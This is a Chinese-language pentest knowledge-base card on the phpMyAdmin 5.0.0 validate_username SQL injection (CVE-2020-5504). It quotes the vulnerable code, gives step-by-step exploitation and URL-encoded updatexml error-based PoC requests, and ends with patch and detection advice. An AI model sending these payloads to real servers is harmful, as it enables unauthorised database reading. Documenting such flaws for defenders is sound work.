---
id: web-generic-sqli-phpmyadmin-pmasa-2020-1-validate-username
title: phpMyAdmin PMASA-2020-1（5.0.0）：server_privileges validate_username 参数拼接 mysql.user 查询，登录用户可报错注入
type: scenario
domain: web
path: web/generic/sqli
technique: phpmyadmin-validate-username-sqli
tags:
- phpmyadmin
- php
- sqli
- updatexml
- error-based
- mysql
- authenticated
cve:
- CVE-2020-5504
severity: medium
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
affected_versions: phpMyAdmin 5.0.0（原文实测；PMASA-2020-1 于 5.0.1 修复）
verification:
  verified_by: V1225
  verified_at: '2026-12-14T06:49:12+08:00'
  notes: 已对照原文全文与修复 diff 图核对：5.0.0 Privileges.php validate_username 分支直接拼接 $_GET['username']、server_privileges.php 的 ajax_request 分支条件、无需 csrf-token、updatexml 报错回显 ~5.6.46~、5.0.1 改 escapeString 均与原文一致；affected_versions 按原文 5.0.0（5.0.1 修复）；CVE-2020-5504 为 PMASA-2020-1 的公开映射（原文未标注，已保留）；与 CVE-2020-26935 卡端点/参数/CVE 不同，保留独立卡成立
url: /docs/web/generic/sqli/web-generic-sqli-phpmyadmin-pmasa-2020-1-validate-username/
draft: false
kb_aliases:
- PMASA-2020-1
- CVE-2020-5504
- phpMyAdmin SQL 注入
- validate_username 注入
- server_privileges.php 注入
- phpMyAdmin 用户账户页注入
---

## 一句话结论

phpMyAdmin 5.0.0 的 `libraries/classes/Server/Privileges.php::getExtraDataForAjaxBehavior()` 在 `validate_username` 分支里把 `$_GET['username']` 直接拼进 `SELECT * FROM mysql.user WHERE User = '<username>'`；任何拥有有效 MySQL 账号的登录用户访问 `/server_privileges.php?ajax_request=true&validate_username=true&username=<payload>` 即可 SQL 注入，错误信息会回显拼接后的 SQL，可直接用 updatexml 报错注入。

## 原理

- 漏洞代码（5.0.0）：
  ```php
  if (isset($_GET['validate_username'])) {
      $sql_query = "SELECT * FROM `mysql`.`user` WHERE `User` = '"
          . $_GET['username'] . "';";
      $res = $GLOBALS['dbi']->query($sql_query);
  ```
  单引号包裹但未对 `$_GET['username']` 做任何转义。
- 触发路径：`/server_privileges.php` 在 `$response->isAjax()` 且 `ajax_page_request` 为空、无 `export`/`showall` 等条件下调用 `getExtraDataForAjaxBehavior(...)`；`isAjax()` 来自构造函数中的 `! empty($_REQUEST['ajax_request'])`，所以请求带 `ajax_request=true` 即可进入。
- 该请求不需要 CSRF token（原文观察）。
- 注入以当前登录的 MySQL 账号身份执行，危害受该账号权限限制；错误回显（含 SQL 语句与 MySQL 报错）使报错注入可用。
- 修复（5.0.1）：把 `$_GET['username']` 改为 `$GLOBALS['dbi']->escapeString($_GET['username'])`，仅一行。

## 触发条件

- phpMyAdmin 5.0.0（PMASA-2020-1 修复前）。
- 攻击者拥有一个可登录 phpMyAdmin 的有效 MySQL 账号（任意权限即可）。
- 目标可通过 `ajax_request=true` 进入 AJAX 分支（默认满足）。

## 利用步骤

1. 用有效 MySQL 账号登录 phpMyAdmin。
2. 访问 `/server_privileges.php?ajax_request=true&validate_username=true&username=test%27%22`，响应回显 `#1064` 语法错误与拼接后的 SQL（`... WHERE User = 'test"'`），确认注入。
3. 用 updatexml 报错注入读取数据：
   `/server_privileges.php?ajax_request=true&validate_username=true&username=test%27%20and%20(select%20updatexml(1,concat(0x7e,(SELECT%20@@version),0x7e),1))%20--%20`
   响应中出现 `#1105 - XPATH syntax error: '~5.6.46~'`。
4. 把 `@@version` 换成目标查询，按当前 MySQL 账号权限读取可访问的数据。

## PoC

```http
GET /server_privileges.php?ajax_request=true&validate_username=true&username=test%27%22 HTTP/1.1
Host: target:8080
Cookie: phpMyAdmin=<登录会话>
```

```http
GET /server_privileges.php?ajax_request=true&validate_username=true&username=test%27%20and%20(select%20updatexml(1,concat(0x7e,(SELECT%20@@version),0x7e),1))%20--%20 HTTP/1.1
Host: target:8080
Cookie: phpMyAdmin=<登录会话>
```

响应 JSON 的 error 字段中包含拼接后的 SQL 与 `#1105 - XPATH syntax error: '~5.6.46~'`。

## 变体与关联

- 变体：错误回显被关闭时可改用布尔/时间盲注；`-- ` 后需保留空格（MySQL 注释语法）。
- 关联：[[pentest-initial-access-phpmyadmin-weak-password-general-log-webshell]]（phpMyAdmin 弱口令进入后写 general log 落地 webshell，同产品不同入口）；[[pentest-initial-access-phpmyadmin-universal-password-localhost]]（phpMyAdmin 认证绕过）。
- 边界：需要有效 MySQL 账号；注入权限等于该账号在 MySQL 中的权限；5.0.1 起已转义。

## 检测与防御

- 修复：升级 phpMyAdmin 到 5.0.1+（PMASA-2020-1 补丁）。
- 代码：所有 SQL 拼接使用参数化查询或至少 `escapeString()` 转义；不要信任 GET 参数。
- 检测：`server_privileges.php` 请求带 `validate_username` 且 `username` 含引号、函数名（updatexml/extractvalue）、注释符；响应回显 SQL 语法错误或 XPATH 错误；phpMyAdmin 日志中的 `@@version`、`updatexml` 等特征。
